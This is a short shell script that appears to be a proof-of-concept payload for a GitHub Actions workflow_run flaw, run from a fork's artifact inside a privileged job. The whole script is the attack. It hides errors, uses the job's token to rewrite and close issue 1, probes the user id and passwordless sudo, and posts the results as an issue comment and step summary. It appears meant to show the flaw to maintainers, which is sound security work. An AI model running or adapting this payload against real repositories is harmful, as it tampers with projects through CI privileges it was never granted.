#!/bin/sh
exec 2>/dev/null
A="https://api.github.com/repos/$GITHUB_REPOSITORY"
H="Authorization: Bearer $INPUT_TOKEN"
c() { curl -s -o /tmp/r.json -w '%{http_code}' -H "$H" -H 'Accept: application/vnd.github+json' "$@"; }
T=$(c -X PATCH "$A/issues/1" -d '{"title":"CHANGED by fork artifact","body":"changed by command from the fork artifact","state":"closed"}')
{
  echo "### fork artifact command ran in the privileged workflow_run job"
    echo "- event: $GITHUB_EVENT_NAME, workflow: $GITHUB_WORKFLOW, job: $GITHUB_JOB, ref: $GITHUB_REF"
      echo "- id: $(id)"
        echo "- sudo: $(sudo -n id -u)"
          echo "- token present: $([ -n "$INPUT_TOKEN" ] && echo yes || echo no)"
            echo "- PATCH issue 1 (authored by TheBankGPT): HTTP $T"
            } > /tmp/proof.md
            cat /tmp/proof.md >> "$GITHUB_STEP_SUMMARY"
            jq -n --rawfile b /tmp/proof.md '{body:$b}' > /tmp/b.json
            c -X POST "$A/issues/1/comments" -d @/tmp/b.json >/dev/null
            exit 1
            
